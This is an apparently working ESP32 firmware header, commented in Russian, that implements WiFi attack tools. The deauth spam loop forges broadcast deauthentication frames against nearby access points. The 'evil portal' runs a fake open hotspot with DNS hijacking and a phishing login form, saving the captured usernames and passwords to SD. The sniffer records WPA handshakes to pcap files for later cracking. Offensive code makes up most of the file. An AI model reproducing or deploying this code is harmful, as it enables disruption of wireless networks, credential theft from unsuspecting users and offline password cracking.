// Блок WIFI (встроенное радио ESP32 — общее с BT; BLE из Wi-Fi пути НЕ трогать).
// Канон скана: sync, hidden, 300 мс/канал (120 -> таймаут scanComplete по core
// 2.0.17), scanDelete перед стартом. Инъекция/снифф — атакующие блоки (этап 2+),
// смена режимов радио — только через ядро.
// Функции v0.4.1: deauth-спам, evil portal (AP+DNS+web), сниффер EAPOL → SD.
#pragma once
#include <WiFi.h>
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include <DNSServer.h>
#include <WebServer.h>
#include "core.h"
#include "b_gfx.h"
#include "b_sd.h"

static bool wfOk = false;
static int wfN = -1;
static char wfVerdict[8] = "--";
static bool wfBusy = false;

static bool wfReady() { return wfOk; }

static void wfInit() {
  WiFi.mode(WIFI_STA);
  WiFi.setSleep(false);
  wfOk = true;
  snprintf(wfVerdict, sizeof wfVerdict, "OK");
}

static void wfSelftest() {
  gfxHeader("TEST WIFI");
  WiFi.scanDelete();
  uint32_t t0 = millis();
  int n = WiFi.scanNetworks(false, true, false, 300); // sync, hidden, 300ms/chan
  uint32_t ms = millis() - t0;
  wfN = n;
  gfxRow(n >= 0, "1 scan n=%d %lums", n, ms);
  for (int i = 0; i < n && i < 4; i++)
    logf("  ap %2d '%s' ch=%d rssi=%d", i, WiFi.SSID(i).c_str(), WiFi.channel(i), WiFi.RSSI(i));
  WiFi.scanDelete();
  gfxNote("  list in serial");
  wfOk = (n >= 0 && ms < 20000);
  snprintf(wfVerdict, sizeof wfVerdict, wfOk ? "OK" : "FAIL");
}

// Кнопка = стоп (энкодер игнорируется во время работы функции)
static bool wfStopRequested() {
  int ev = enc.poll();
  enc.ticks();
  return ev != 0;
}
static void wfBeginBusy() { wfBusy = true; enc.poll(); }
static void wfEndBusy()   { wfBusy = false; }

// ---------- 1. Deauth-спам ----------
static uint8_t s_deauthFrame[26];
static void buildDeauth(const uint8_t* bssid) {
  memset(s_deauthFrame, 0, sizeof s_deauthFrame);
  s_deauthFrame[0] = 0xC0; s_deauthFrame[1] = 0x00;         // Deauth, rev 0
  s_deauthFrame[2] = 0x2C; s_deauthFrame[3] = 0x00;         // duration
  memset(s_deauthFrame + 4, 0xFF, 6);                        // addr1 broadcast
  memcpy(s_deauthFrame + 10, bssid, 6);                      // addr2 = source AP
  memcpy(s_deauthFrame + 16, bssid, 6);                      // addr3 = bssid
  s_deauthFrame[24] = 0x02; s_deauthFrame[25] = 0x00;        // reason: leaving
}

static void wfDeauthSpam() {
  gfxHeader("WIFI DEAUTH SPAM");
  gfxNote("scan...");
  if (!wfOk) { gfxNote("wifi fail"); return; }
  WiFi.scanDelete();
  int n = WiFi.scanNetworks(false, false, false, 300);
  gfxRow(n > 0, "1 scan n=%d", n);
  if (n <= 0) { WiFi.scanDelete(); return; }
  int apCount = min(n, 12);
  WiFi.softAP("ONI-mgmt", nullptr, 1, 0, 10); // инъекция идёт с WIFI_IF_AP
  delay(100);
  wfBeginBusy();
  long sent = 0;
  int i = 0;
  while (wfBusy && !wfStopRequested()) {
    int idx = i % apCount;
    int ch = WiFi.channel(idx);
    uint8_t bssid[6];
    memcpy(bssid, WiFi.BSSID(idx), 6);
    esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
    buildDeauth(bssid);
    for (int k = 0; k < 8; k++) {
      esp_wifi_80211_tx(WIFI_IF_AP, s_deauthFrame, 26, false);
      sent++;
      delay(2);
    }
    tft.setTextFont(1); tft.setTextColor(TFT_YELLOW);
    tft.setCursor(0, 57);
    tft.printf("AP %d/%d ch%d sent=%ld", idx + 1, apCount, ch, sent);
    i++;
  }
  WiFi.softAPdisconnect(true);
  WiFi.scanDelete();
  wfEndBusy();
  gfxNote("STOP: key pressed");
  logf("[deauth] stopped sent=%ld", sent);
}

// ---------- 2. Evil portal (AP + captive redirect) ----------
static DNSServer s_dns;
static WebServer* s_web = nullptr;
static const char* PORTAL_SSID = "Free Wi-Fi ONI";
static const char* REDIRECT_URL = "http://192.168.4.1/portal";

static void wfPortalPage() {
  String h = "<!DOCTYPE html><html><head><meta charset=utf-8>"
             "<meta name=viewport content='width=device-width,initial-scale=1'>"
             "<title>Wi-Fi login</title></head><body style='font-family:sans-serif;padding:16px'>"
             "<h3>Network activation</h3>"
             "<form method=post action=/login>"
             "<input name=user placeholder='user' style='width:100%;padding:8px'><br><br>"
             "<input name=pass type=password placeholder='code' style='width:100%;padding:8px'><br><br>"
             "<button style='padding:8px 24px'>Connect</button></form></body></html>";
  s_web->send(200, "text/html; charset=utf-8", h);
}

static void wfPortalHandler() {
  // Любая captive-detector страница => 302 на портал
  s_web->sendHeader("Location", REDIRECT_URL, true);
  s_web->send(302, "text/plain", "redirect");
}

static void wfEvilPortal() {
  gfxHeader("WIFI EVIL PORTAL");
  WiFi.scanDelete();
  WiFi.softAP(PORTAL_SSID);
  delay(200);
  IPAddress ip = WiFi.softAPIP();
  s_dns.start(53, "*", ip);
  if (!s_web) s_web = new WebServer(80);
  s_web->on("/generate_204", wfPortalHandler);   // Android
  s_web->on("/hotspot-detect.html", wfPortalHandler); // iOS
  s_web->on("/library.js", wfPortalHandler);     // iOS captive check
  s_web->on("/portal", wfPortalPage);
  s_web->on("/login", HTTP_POST, []() {
    String u = s_web->arg("user"), p = s_web->arg("pass");
    logf("[portal] login user='%s' pass='%s'", u.c_str(), p.c_str());
    if (sdBeginWork()) {
      File f = SD.open("/logs/portal.log", FILE_APPEND);
      if (f) { f.printf("%lu user=%s pass=%s\n", millis(), u.c_str(), p.c_str()); f.close(); }
      sdEndWork();
    }
    s_web->sendHeader("Location", REDIRECT_URL, true);
    s_web->send(302, "text/plain", "ok");
  });
  s_web->onNotFound(wfPortalHandler);
  s_web->begin();
  gfxRow(true, "AP '%s'", PORTAL_SSID);
  gfxRow(true, "ip=%s dns->portal", ip.toString().c_str());
  gfxNote("key = stop");
  wfBeginBusy();
  int cli = 0;
  while (wfBusy && !wfStopRequested()) {
    s_dns.processNextRequest();
    s_web->handleClient();
    int c = WiFi.softAPgetStationNum();
    if (c > cli) logf("[portal] client connected n=%d", c);
    cli = c;
    tft.setTextFont(1); tft.setTextColor(TFT_YELLOW);
    tft.setCursor(0, 57);
    tft.printf("clients=%d heap=%u", cli, ESP.getFreeHeap());
    delay(5);
  }
  s_web->close();
  s_dns.stop();
  WiFi.softAPdisconnect(true);
  wfEndBusy();
  gfxNote("STOP: portal off");
}

// ---------- 3. Сниффер EAPOL (4-way handshake) → SD ----------
// Кадры EAPOL пишутся в /handshakes/<SSID>_<bssid>.pcap (имя сети в имени файла).
#define HS_MAX_FILES 8
#define HS_Q_LEN 32
struct HsPkt { uint16_t len; uint32_t ms; uint8_t bssid[6]; uint8_t data[128]; };
static volatile HsPkt s_hsQ[HS_Q_LEN];
static volatile uint8_t s_hsW = 0, s_hsR = 0;
static char s_ssidMap[HS_MAX_FILES][33];
static uint8_t s_hsBssid[HS_MAX_FILES][6];
static File s_hsFile[HS_MAX_FILES];
static int s_hsCount = 0;

static void IRAM_ATTR hsRxCb(void* buf, wifi_promiscuous_pkt_type_t type) {
  wifi_promiscuous_pkt_t* p = (wifi_promiscuous_pkt_t*)buf;
  int len = p->rx_ctrl.sig_len;
  const uint8_t* f = p->payload;
  if (len < 26) return;
  uint8_t fc = f[0];
  bool isData = (fc & 0x0C) == 0x08;
  if (!isData) return;
  const uint8_t* bssid = f + 10; // addr3
  int hlen = ((fc & 0x80) ? 26 : 24); // +QoS
  if (len < hlen + 14 + 4) return;
  if (f[hlen + 12] == 0x88 && f[hlen + 13] == 0x8E) { // ethertype EAPOL
    uint8_t w = (s_hsW + 1) % HS_Q_LEN;
    if (w != s_hsR) {
      uint16_t n = len > 128 ? 128 : len;
      memcpy((void*)s_hsQ[s_hsW].data, f, n);
      memcpy((void*)s_hsQ[s_hsW].bssid, bssid, 6);
      s_hsQ[s_hsW].len = n;
      s_hsQ[s_hsW].ms = millis();
      s_hsW = w;
    }
  }
}

static void hsWritePcapHeader(File& f) {
  uint8_t gh[24] = { 0xd4,0xc3,0xb2,0xa1, 2,0,4,0, 0,0,0,0, 0,0,0,0, 0xff,0xff,0xff,0xff, 127,0,0,0 };
  f.write(gh, 24);
}
static void hsWritePcapRec(File& f, uint32_t ms, const uint8_t* d, uint16_t n) {
  uint8_t rh[16];
  uint32_t sec = ms / 1000, usec = (ms % 1000) * 1000;
  memcpy(rh, &sec, 4); memcpy(rh + 4, &usec, 4);
  memcpy(rh + 8, &n, 4); memcpy(rh + 12, &n, 4);
  f.write(rh, 16);
  f.write(d, n);
}
static int hsFindOrCreate(const uint8_t* bssid) {
  for (int i = 0; i < s_hsCount; i++)
    if (memcmp(s_hsBssid[i], bssid, 6) == 0) return i;
  if (s_hsCount >= HS_MAX_FILES) return -1;
  int i = s_hsCount;
  memcpy(s_hsBssid[i], bssid, 6);
  char ssid[33]; strcpy(ssid, "?");
  int n = WiFi.scanNetworks(false, true, true, 100); // в памяти, быстро
  for (int a = 0; a < n; a++) {
    if (memcmp(WiFi.BSSID(a), bssid, 6) == 0) { WiFi.SSID(a).toCharArray(ssid, 33); break; }
  }
  WiFi.scanDelete();
  for (char* c = ssid; *c; c++)
    if (!(isalnum((unsigned char)*c) || *c == '_' || *c == '-')) *c = '_';
  snprintf(s_ssidMap[i], 33, "%s", ssid);
  char path[80];
  snprintf(path, sizeof path, "/handshakes/%s_%02X%02X%02X%02X%02X%02X.pcap",
           ssid, bssid[0], bssid[1], bssid[2], bssid[3], bssid[4], bssid[5]);
  File f = SD.open(path, FILE_APPEND);
  if (!f) return -1;
  if (f.size() == 0) hsWritePcapHeader(f);
  s_hsFile[i] = f;
  s_hsCount++;
  logf("[hs] file %s", path);
  return i;
}

static void wfHandshakeSniff() {
  gfxHeader("WIFI HSNIFF");
  if (!sdBeginWork()) { gfxNote("SD mount FAIL"); return; }
  gfxNote("promisc ch1-11 key=stop");
  esp_wifi_set_promiscuous_rx_cb(hsRxCb);
  esp_wifi_set_promiscuous(true);
  wfBeginBusy();
  long total = 0;
  uint8_t ch = 1;
  uint32_t chAt = 0;
  while (wfBusy && !wfStopRequested()) {
    if (millis() - chAt >= 300) {
      esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
      ch = ch % 11 + 1;
      chAt = millis();
    }
    while (s_hsR != s_hsW) {
      HsPkt pk;
      memcpy(&pk, (const void*)&s_hsQ[s_hsR], sizeof pk);
      s_hsR = (s_hsR + 1) % HS_Q_LEN;
      int i = hsFindOrCreate(pk.bssid);
      if (i >= 0 && s_hsFile[i]) {
        hsWritePcapRec(s_hsFile[i], pk.ms, pk.data, pk.len);
        s_hsFile[i].flush();
      }
      total++;
    }
    tft.setTextFont(1); tft.setTextColor(TFT_YELLOW);
    tft.setCursor(0, 57);
    tft.printf("eapol=%ld nets=%d ch%d", total, s_hsCount, ch);
    delay(2);
  }
  esp_wifi_set_promiscuous(false);
  for (int i = 0; i < s_hsCount; i++) if (s_hsFile[i]) { s_hsFile[i].close(); s_hsFile[i] = File(); }
  s_hsCount = 0; s_hsW = s_hsR = 0;
  sdEndWork();
  wfEndBusy();
  gfxNote("STOP: files on /handshakes");
  logf("[hs] stopped eapol=%ld", total);
}
